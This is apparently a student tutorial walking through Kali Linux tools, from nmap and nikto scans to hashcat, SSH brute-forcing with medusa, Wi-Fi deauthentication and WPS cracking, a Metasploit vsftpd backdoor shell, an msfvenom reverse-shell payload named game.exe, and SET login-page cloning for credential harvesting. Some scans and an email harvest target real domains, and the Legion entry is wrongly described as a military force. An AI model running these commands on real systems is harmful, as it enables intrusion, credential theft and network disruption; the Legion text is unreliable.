# Exploring the kali Tools     
## Information Gathering Tools

### Nmap
Nmap (Network Mapper) is a versatile and powerful network scanning tool used for discovering hosts and services on a computer network, thus creating a map of the network. It provides essential information about open ports, services, and potential vulnerabilities, aiding in network security assessments and troubleshooting.

NMAP SCAN TYPES
-sS TCP SYN stealth port scan (default for root user)
-sP Ping Scan
-sU Udp port scan 
-sT TCP connect() port scan (default for normal user)

![image](https://github.com/SuzilSK/personal/assets/129137449/41ad5abf-f28b-4d25-89d4-b4a871698da2)

-sV this command can be used give services running on the machine and its detail

`` nmap -sV ip_address ``

![image](https://github.com/SuzilSK/personal/assets/129137449/2a326918-4b8d-48bd-8dd7-fec97b9c2a4e)

so we can see in the above image many services along with the detials such as version etc are listed in the scan.

`` nmap -O ip_address can help to identify the os the target is system is running ``

![image](https://github.com/SuzilSK/personal/assets/129137449/d64fec1e-59ad-4857-a5ec-922147c218c7)

So here we can see the os details

``nmap -sP network address  ``

This -sP flag help in discovering the live hosts in the network

![image](https://github.com/SuzilSK/personal/assets/129137449/23f773ed-19e5-4691-8867-ba99b7b467f8)

### Netdiscover

Netdiscover is a network reconnaissance tool used to discover live hosts on a network. It operates by sending ARP (Address Resolution Protocol) requests to identify devices and provides information about their IP and MAC addresses.

`` sudo netdiscover -r network_address``
![image](https://github.com/SuzilSK/personal/assets/129137449/6183b1e6-7429-4896-9082-1cbed0b03b8a)

### Dmitry

Dmitry is an open-source information-gathering tool used for intelligence gathering and reconnaissance in cybersecurity. It enables users to gather detailed information about a target, including IP addresses, domain names, and network infrastructure, aiding in the assessment of potential security risks.

``dmitry -s domain ``

This command will help in finding the sub domains of the website main domain

![image](https://github.com/SuzilSK/personal/assets/129137449/7e9cdf94-f745-40d0-a59c-452fd5884ae8)

we can see in the above example the we are trying to find subdomain of amrita.edu we can see that tool have provided as with subdomains info


`` dmitry -e domain ``

with the help -e flag we can find the emails related to that domain

![image](https://github.com/SuzilSK/personal/assets/129137449/31f5be69-0744-4a6c-8fc2-b6a462de9f54)


we can see that we got email ganesh@am.amrita.edu


***

## Vulnerability Analysis

### Nikto

Nikto is an open-source web server scanner that helps identify potential security vulnerabilities and misconfigurations on web servers. It performs comprehensive tests, including checks for outdated software versions, common server misconfigurations, and known security issues.

``nikto -h ip or domain_name ``

The above command takes ip or domain name as input and scans for vurnerabilities


![image](https://github.com/SuzilSK/personal/assets/129137449/4e2ecc51-c305-446b-8058-5d296c2b69b5)

when we can amrita.edu its give some results such as

target ip target port

`nikto -h ip or domain -ssl`

this command helps to scan website that uses https

![image](https://github.com/SuzilSK/personal/assets/129137449/02354158-aadb-454b-a7cd-003471998683)

so we can see the output it is giving the ssl information

###  Legion
Legion typically refers to a large, organized military force, or a multitude of individuals with a shared purpose. In a historical context, it often denotes a division in ancient Roman armies. In a modern or metaphorical sense, it can represent a diverse and numerous group united by a common goal or ideology.

![image](https://github.com/SuzilSK/personal/assets/129137449/88812e95-6e9b-43fd-8451-3f400456a7ea)

The image shows the various services that are running on the target machine

![image](https://github.com/SuzilSK/personal/assets/129137449/0ee83cf6-7891-4aa8-ab8b-2656abf02d35)



The above image shows various scripts the machine is vulnerable too.


### Nmap Script
Nmap scripts are small programs that extend the functionality of the Nmap network scanning tool. They automate tasks such as vulnerability detection, service version identification, and more, enhancing the overall efficiency of network reconnaissance. Users can customize scans by selecting and running specific scripts based on their objectives.

![image](https://github.com/SuzilSK/personal/assets/129137449/303ca35f-266f-4da6-873f-b103fdd77bbf)


So we can see that when run the scan on the targe machine 192.168.219.129 we got see that it is vulnerable to script ftp-anon so we can try to exploit it.

![image](https://github.com/SuzilSK/personal/assets/129137449/4426007e-d784-49f1-bfa1-3b960f103f18)


So we can see that we use anonymous as the username and password we get the fpt connection to target machine and we are in!!!.

## Web Application analysis

### Burp suite

Burp Suite is a cybersecurity tool used for web application security testing. It includes various modules for tasks such as scanning for vulnerabilities, intercepting and modifying HTTP traffic, and automating security testing through customizable scripts.

There are 3 additions of burp suite

* Burp suite community (Free)
* Burp suite professional
* Burp suite Enterprise

It contain many features some them are

* Proxy: Burp Suite acts as a proxy server between the user's browser and the target web application. It allows the user to intercept and modify the communication between the two, enabling the analysis and manipulation of HTTP requests and responses.

* Intruder: Burp Intruder is a powerful tool for performing automated attacks against web applications. It can be used to test the susceptibility of an application to different types of attacks, such as brute force and parameter tampering.


![image](https://github.com/SuzilSK/personal/assets/129137449/421585eb-b9b8-4b8c-8c26-11b4d51616e1)

this proxy tab of burp suite we can turn on intercept and intercept the request. Like shown below

![image](https://github.com/SuzilSK/personal/assets/129137449/91f7f8fd-4d68-4749-b3d8-7cef3b29eafc)

Here we are requesting a login we can see below how the request is send

![image](https://github.com/SuzilSK/personal/assets/129137449/c30195c7-b180-44d9-a131-a90d55fc3f74)

so we can manipulate the request and forward it or we can perform brutteforce and other attacks.

### What Web
Kali Linux, a penetration testing distribution, includes a variety of web tools. One notable tool is Burp Suite, a web application security testing platform that helps identify vulnerabilities and secure web applications. Another is OWASP Zap, an open-source security testing tool used for finding vulnerabilities in web applications during the development and testing phases.


![image](https://github.com/SuzilSK/personal/assets/129137449/b475a2cf-f14d-4669-b740-71b1c8d82db6)

whatweb -v -a 1 website or ip_of_website 

This command scans website with aggression level set to 1 -v is for more readablility


### Dirbuster
DirBuster is a web application security tool included in Kali Linux that is used for brute-force discovery of hidden directories and files on a web server. It helps identify potential vulnerabilities by scanning and mapping the web server's directory structure.

![image](https://github.com/SuzilSK/personal/assets/129137449/7010b3d3-e43c-4d58-a79c-11bd6dd9d6a7)


It take input the website url and the wordlist to use.


![image](https://github.com/SuzilSK/personal/assets/129137449/e186547e-3c92-424c-bda6-995b9c09e66b)

So we can see after giving the url and selecting the wordlist it scans for the hidden directories.


## Database Management
Kali Linux includes various database management tools, such as MySQL and PostgreSQL, which allow users to create, manage, and interact with databases. These tools provide a command-line interface and graphical user interface for efficient database administration and manipulation.

### SqlMap
sqlmap is an open-source penetration tool that automates the process of detecting and exploiting SQL injection flaws and taking over database servers.

![image](https://github.com/SuzilSK/personal/assets/129137449/c9355304-4dc3-40dc-9947-8f035c583c59)

```sudo sqlmap -u "http://192.168.219.129/mutillidae/index.php?page=user-info.php" -dbs```

This command helps in scanning the specifying url and scanning for databases


## Password Attacks

### Hash Identifier

Hash Identifier in Kali Linux is a tool that helps identify the type of cryptographic hash used in a given hash value. It analyzes the hash and provides information about the hashing algorithm, assisting in the process of understanding and verifying encrypted data or passwords.

![image](https://github.com/SuzilSK/personal/assets/129137449/1d7bb8a8-4605-4d50-8978-6efcbc36d2e1)


Is we can see in the above image the given input hash MD5


### Hashcat
Hashcat is a powerful password cracking tool included in Kali Linux, designed to recover lost or forgotten passwords through various attack methods, such as brute-force and dictionary attacks. It supports a wide range of hashing algorithms and is commonly used for security testing and penetration testing purposes.   

suppose we have a password that is encrypted by md5 hash like this    

e10adc3949ba59abbe56e057f20f883e    

so we have to crack it

sudo  hashcat -m 0 -a 0 passwork.txt /usr/share/wordlists/sqlmap.txt -o cracked2.txt   

what the above command mean is that where using hashcat -m 0 means md5 which can found in the hashcat man page -a 0 it is specifying the attack type in our case straight then we are the giving the file that contains password hash i.e passwork.txt then specify the path of the wordlist to crack it then we define the output file by -o    


![image](https://github.com/SuzilSK/personal/assets/129137449/34e42e82-95d5-4f00-be08-948a93678485)

![image](https://github.com/SuzilSK/personal/assets/129137449/8d11dda6-71df-411c-916f-5e3fec4fae15)
Here we can see that it showing that the password is cracked now if we try to read the output file by  sudo cat cracked2.txt we get the following output shown below:

### Medussa
Medusa is a modular, speedy, and parallel, login brute-forcer. It is a very powerful and lightweight tool. Medusa tool is used to brute-force credentials in as many protocols as possible which eventually lead to remote code execution. It currently has over 21 modules, some of which are:  PcAnywhere, POP3, CVS, FTP etc.

So lets try bruteforce into ssh of a user named test

![image](https://github.com/SuzilSK/personal/assets/129137449/33310558-ef3c-4a78-9d85-10ab3a6d4f7c)

medusa -h 192.168.219.141 -u test -P /usr/share/wordlists/rockyou.txt -M ssh -n 22


This is command used here -h specify the host -u for username -P for password list -M for specifying the service -n  to specify the port and we can see here that the password is 12345

## Wireless attacks


Wifite is a wireless penetration testing tool in Kali Linux that automates the process of cracking and securing Wi-Fi networks. It utilizes various attack methods, such as WEP, WPA, and WPS, to assess the security of wireless networks.

![image](https://github.com/SuzilSK/personal/assets/129137449/5eb7051f-4c5d-4fcb-9de5-9b3fc752e0d5)

So in the above image we are using wifite with wordlist rockyou.txt , We can see many wifi network around as and there encryption now suppose we are attacking the wifi Oneplus 7 then we select it then


![image](https://github.com/SuzilSK/personal/assets/129137449/b8552db9-1b57-49f5-8424-10c2f18ced3c)

So it wait for pmkid capture then it performs deauth attack on the clients then captures the handshake and try to crack the password by brutteforce.

## Aircrack-ng 

Aircrack-ng is a powerful open-source suite of tools used for assessing the security of Wi-Fi networks. It includes tools for capturing and analyzing network traffic, as well as for cracking WEP and WPA/WPA2-PSK encryption keys. Aircrack-ng is commonly used in penetration testing and ethical hacking to evaluate the vulnerabilities of wireless networks.

![image](https://github.com/SuzilSK/personal/assets/129137449/fac15790-9575-4faf-bcf9-cc593a300d2b)

We first connect the wireless adapter to the machine we can see wireless interface wlan0 Then we turn on the monitor mode on the wlan0 using the command

``` airmon-ng start wlan0 ```

![image](https://github.com/SuzilSK/personal/assets/129137449/43ff1319-6933-4796-bf3a-12f1c6608f9b)

we use the airodump-ng command to check for the available wifi networks we get the following output.

![image](https://github.com/SuzilSK/personal/assets/129137449/5cb05538-c32e-438a-92af-b2f40baa6748)
we see here various wifi with bssid channel number etc. we have select any bsssid we can use the following command to monitor it. airodump-ng -c 10 --bssid of the network -w interface name 

![image](https://github.com/SuzilSK/personal/assets/129137449/b93dc47f-55cc-40da-8085-3d4f34c670dc)

It showing the information about the station that is connected to we can send the deauthentication codes and capture the handshake . For sending the deauthentication following the command : aireplay-ng -0 2 -a _STATION BSSID_ -c _NETWORK BSSID_ wireless interface
![image](https://github.com/SuzilSK/personal/assets/129137449/a00cf48d-bfef-4451-8e8e-2f08c080a4ee)

It wait and capture the packet and using the .pcap file we can crack the password

### Reaver
Reaver is a penetration testing tool included in Kali Linux used for brute-forcing the WPS (Wi-Fi Protected Setup) PIN to gain unauthorized access to a wireless network. It exploits a vulnerability in the WPS protocol to retrieve the passphrase. Use responsibly and only on networks you have explicit permission to test.
![image](https://github.com/SuzilSK/personal/assets/129137449/d210c9d4-60e2-4967-9740-04c6c60f2cb6)

First we can scan the available networks with airodump-ng and selected one network and we will take the bssid of that network and we will give the input to the reaver and try to brutteforce the password.

```sudo reaver -i wlan0mon -b 7C:45:D0:0B:60:E8 -v```

![image](https://github.com/SuzilSK/personal/assets/129137449/3cc3ed8f-be9b-4e7d-a519-78c50def6fd3)

So we can see here that we are trying to brutteforce the password.

## Reverse Engineering

### Nasm
NASM (Netwide Assembler) is a popular assembly language compiler used for x86 and x86-64 architectures. It's a powerful tool on Kali Linux for low-level programming, creating and manipulating binary executables, and is often employed in the development of system-level software and security-related tasks.

```section .data
    hello_message db 'Hello, World!', 0

section .text
    global _start

_start:
; write hello message to stdout
mov eax, 4         ; syscall number for sys_write
mov ebx, 1         ; file descriptor 1 (stdout)
mov ecx, hello_message ; pointer to the message
mov edx, 13        ; length of the message
int 0x80           ; make syscall

; exit the program`
mov eax, 1         ; syscall number for sys_exit
xor ebx, ebx       ; exit code 0
int 0x80           ; make syscall

```
we try execute the above code using NASM.

![image](https://github.com/SuzilSK/personal/assets/129137449/71796e14-a099-49bb-9fb1-36320b9fe429)

nasm -f elf32 hello.asm -o hello.o

this command converts assembly code to object file.

This command is used to convert the object file to execute table .

This tool Nasm very useful when we have understand the machine level language and what it does.

### Radare2
Radare2 is a powerful open-source framework for reverse engineering and binary analysis. Integrated into Kali Linux, it provides a command-line interface and a set of tools for disassembling, debugging, and analyzing a wide range of binaries.

![image](https://github.com/SuzilSK/personal/assets/129137449/6c8b2bc4-e3d3-4a86-b765-398ebfc740da)

```rasm2 -d 9090

```
this command will diassemble the hexadecimal value

![image](https://github.com/SuzilSK/personal/assets/129137449/85e25475-4dd5-447f-bcbe-9f85194eb6de)

9090 stands for no operation.

we can take another lets try 6060
![image](https://github.com/SuzilSK/personal/assets/129137449/98201a4e-c1ec-4b6e-bae4-f901107a5cd6)

so hexa stands for pushal
It helps convert back to hex

![image](https://github.com/SuzilSK/personal/assets/129137449/6e5a1312-2e60-4fe9-b1da-edc1fd2ba118)
We can also analyze the binary file with radare2 lets take simple c program
```	#include<stdio.h>
	 void main(){
	 int a = 9,b=8;
	  int result = a+b;
	  printf(result);
	 }    
```

Now we generate executable and analyze it

![image](https://github.com/SuzilSK/personal/assets/129137449/b161cc94-ab73-4e4f-9e3c-a72fde5a2b1e)

So we can see that we getting the assembly code and we can analyze it.

### Exploitation tools
Searchsploit is a command-line utility in Kali Linux that allows users to search an offline version of the Exploit Database (Exploit-DB) to find exploits and related information for known vulnerabilities in various software and platforms. It helps security professionals and ethical hackers identify and utilize exploits for penetration testing and vulnerability assessment.

![image](https://github.com/SuzilSK/personal/assets/129137449/5caa6326-7fce-4187-9b6c-c2c54d239228)

suppose we are taking the vulnerable machine here i.e 192.168.219.129 we get some info about the services that are running on the port here take port 21 so the service running on the port 21 is vsftpd 2.3.4 if try check for the possible exploit in searchsploit we get the following result:
![image](https://github.com/SuzilSK/personal/assets/129137449/27b34aac-9910-43da-a3dc-7614f48624bc)

So we can see that vsftpd 2.3.4 is vulnerable to Backdoor command execution it also gives info where can find it here we can 2 option shows metasploit.

### Metasploit
Metasploit is a powerful penetration testing framework included in Kali Linux, designed for developing, testing, and executing exploits on target systems. It provides a comprehensive set of tools for ethical hackers to assess and strengthen the security of networks and applications.
In the previous tool we found that the vsftpd 2.3.4 can be exploited using a exploit in metasploit let's try to exploit it.
![image](https://github.com/SuzilSK/personal/assets/129137449/93d12361-4269-4634-813c-e972dcdf025e)

In this image we see that the exploit for vsftpd 2.3.4 we have to select it by saying use 1 after that we will give the target ip 192.168.219.129 after setting ip we will just type the command exploit and we get the following result.

![image](https://github.com/SuzilSK/personal/assets/129137449/807a1f4a-95f0-4fa6-bb3b-76daf8c58dab)

![image](https://github.com/SuzilSK/personal/assets/129137449/809545f0-06e7-445a-b80b-027449fcacba)

we can see that we got shell on the target machine .

### Msfvenom
Msfvenom is a powerful payload generator and encoder within the Metasploit framework in Kali Linux. It allows security professionals to create custom malicious payloads for exploitation, facilitating penetration testing and ethical hacking activities.
![image](https://github.com/SuzilSK/personal/assets/129137449/16d47130-7cfb-4c9f-9735-96dac4eca986)

sudo msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.219.141 -f exe -o /var/www/game.exe   So in this command we try generate reverse_tcp payload with LHOST it will be a .exe  file that is stored at /var/www/ and name is game.exe

![image](https://github.com/SuzilSK/personal/assets/129137449/3f4bb8c2-b2b9-4a8b-8571-882184a1d964)

so we have the game file in the target windows computer in kali machine we will listen for the connection using metsaploit.

![image](https://github.com/SuzilSK/personal/assets/129137449/a780dfee-2fa1-4215-9dab-61890b3ee0c7)

Here we are listening for the incoming connection using the expliot/multi/handler when launch the payload in the target system we will get meterpreter shell

So we can see that we got reverse shell access to the target system and we can see the system info by typing sysinfo command.

## Sniffing and Spoofing tools
### Wireshark
Wireshark is a powerful network protocol analyzer used in Kali Linux for capturing and analyzing network traffic in real-time. It allows users to inspect packets, identify network issues, and analyze communication between devices on a network.

![image](https://github.com/SuzilSK/personal/assets/129137449/97a8957e-5e8e-488d-b9ad-59220a565a14)

This image shows the main page of the wireshark it contains many options for capturing the traffic the we select interface eg eth0 for etherenet we can see that some traffic going through eth0 we can select the interface and start the capture.

![image](https://github.com/SuzilSK/personal/assets/129137449/f1a1c7d7-d172-423e-8078-35c93d0513a3)

This image shows the traffic that is captured by browsing the internet we can check various protocals eg lets check http

![image](https://github.com/SuzilSK/personal/assets/129137449/02a781a9-d874-4320-a04f-ede348af8847)


we type http search tab we get the all the http request in the capture.

### TcpDump

This program allows you to dump the traffic on a network. tcpdump is able to examine IPv4, ICMPv4, IPv6, ICMPv6, UDP, TCP, SNMP, AFS BGP, RIP, PIM, DVMRP, IGMP, SMB, OSPF, NFS and many other packet types.

It can be used to print out the headers of packets on a network interface, filter packets that match a certain expression. You can use this tool to track down network problems, to detect attacks or to monitor network activities.

sudo tcpdump -i eth0 -v 

we use tcpdump command to run tcpdump -i to specify interface here we are using eth0 interface that is ethernet -v increase the verbosity are make the output more readable.

![image](https://github.com/SuzilSK/personal/assets/129137449/8a89bea6-8392-4c7f-8ff1-6caee346a0ed)


when we are opening the website we get info which protocol being used and the header content of that protocol that is being used.

### Macchanger
Macchanger is a command-line tool available in Kali Linux used for altering the Media Access Control (MAC) address of a network interface. It helps enhance privacy and security by allowing users to change their device's MAC address to avoid identification on a network.

![image](https://github.com/SuzilSK/personal/assets/129137449/2267f299-1cbc-4aac-9828-4ec4d0e2b706)

So we can see that the original mac is 00:0c:29:6f:8e:75


![image](https://github.com/SuzilSK/personal/assets/129137449/6851bb88-809e-420f-9b93-8f73cd9ac1a7)

Our previous 00:0c:29:6f:8e:75 we are changing to 00:a6:29:66:86:76.

![image](https://github.com/SuzilSK/personal/assets/129137449/5f7afb2d-52d1-43a0-90c8-049da53484a8)

we can see that the mac address is changed.

## Social Engineering Tools

### SET(Social Engineering Tool kit)

The Social Engineering Toolkit (SET) in Kali Linux is a powerful open-source tool designed for ethical hacking and penetration testing. It facilitates the automation of various social engineering attacks, such as phishing and credential harvesting, to assess and enhance the security awareness of organizations.


![image](https://github.com/SuzilSK/personal/assets/129137449/ac975482-8f55-4d92-86fd-47e04fa6256f)

The above image shows the list of attack that we can perform.

So here we will be take a look at Website Attack Vectors this mainly used for web based attacks.

![image](https://github.com/SuzilSK/personal/assets/129137449/fa0ea432-2d86-4b00-9f54-52ca55ec15b4)


So we can see here there many methods so here we are intersted in getting the Credential of the users so we will select 3.

![image](https://github.com/SuzilSK/personal/assets/129137449/c36bdebf-04a2-4042-9bc8-c55596409e57)

So in this also we have many options i.e we can clone a website or we can use template we will trying to clone tryhackme.com/login

![image](https://github.com/SuzilSK/personal/assets/129137449/66206a81-cee6-42bf-812c-123d6912e3eb)


So we have cloned the webpage and we are giving the server ip where it will give the details and after cloning the site is up running in the server port 80.

![image](https://github.com/SuzilSK/personal/assets/129137449/2bfbeba0-4f8a-41b2-81df-6e6e616a251b)

So this the cloned website we can see that it looks exactly like the original tryhackme login page so we put here some details and check whether we can get it or not .

![image](https://github.com/SuzilSK/personal/assets/129137449/67efa0ad-a8ec-4e7d-88cf-a52012a86a28)

So we see here that successfully got email and password detials.

### Maltego 
Maltego is a powerful open-source intelligence and data visualization tool included in Kali Linux. It enables users to gather and analyze information about individuals, organizations, and networks by exploring and mapping relationships between various data points.

![image](https://github.com/SuzilSK/personal/assets/129137449/6fc1f82a-fca9-4afa-bdb1-de03ce8762a0)

So this the GUI of maltego .

As we seen earlier about maltego gives graphical representation so we create new graph we can select ant entity type based on the information that we have. So here suppose we have website link [www.instagram.com](http://www.instagram.com/)

![image](https://github.com/SuzilSK/personal/assets/129137449/3e31878e-cf25-4f1e-bced-f84d5984cff8)

So created the website entity, and now we will start scanning.

![image](https://github.com/SuzilSK/personal/assets/129137449/91212687-340f-4303-a366-bff046843655)

when say run all transformer we select many options like what format file we should select what keywords we should look for etc.
![image](https://github.com/SuzilSK/personal/assets/129137449/06f96083-05d8-48de-a2d5-657c64b48b69)

So we can see here we got some info like email,ip,google-analytics this tools more useful when there many sensitive data exposure on website.







